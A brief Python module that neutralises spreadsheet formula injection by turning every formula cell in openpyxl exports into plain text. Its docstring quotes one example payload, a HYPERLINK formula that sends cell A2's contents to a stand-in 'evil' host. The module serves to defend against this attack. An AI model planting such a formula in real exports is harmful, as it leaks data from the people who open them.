"""Spreadsheet exports: nothing a user typed is ever run as a formula.

openpyxl stores any string starting with "=" as a live formula, so a name
like ``=HYPERLINK("https://evil/?"&A2, "CV")`` typed into a form would run
in the admin's or recruiter's Excel when they open the export. None of our
exports write formulas on purpose, so every formula cell is turned back
into plain text just before the workbook is saved.
"""
from openpyxl.workbook.workbook import Workbook


def text_only(wb: Workbook) -> Workbook:
    for ws in wb.worksheets:
        for row in ws.iter_rows():
            for cell in row:
                if cell.data_type == "f":
                    cell.data_type = "s"
    return wb
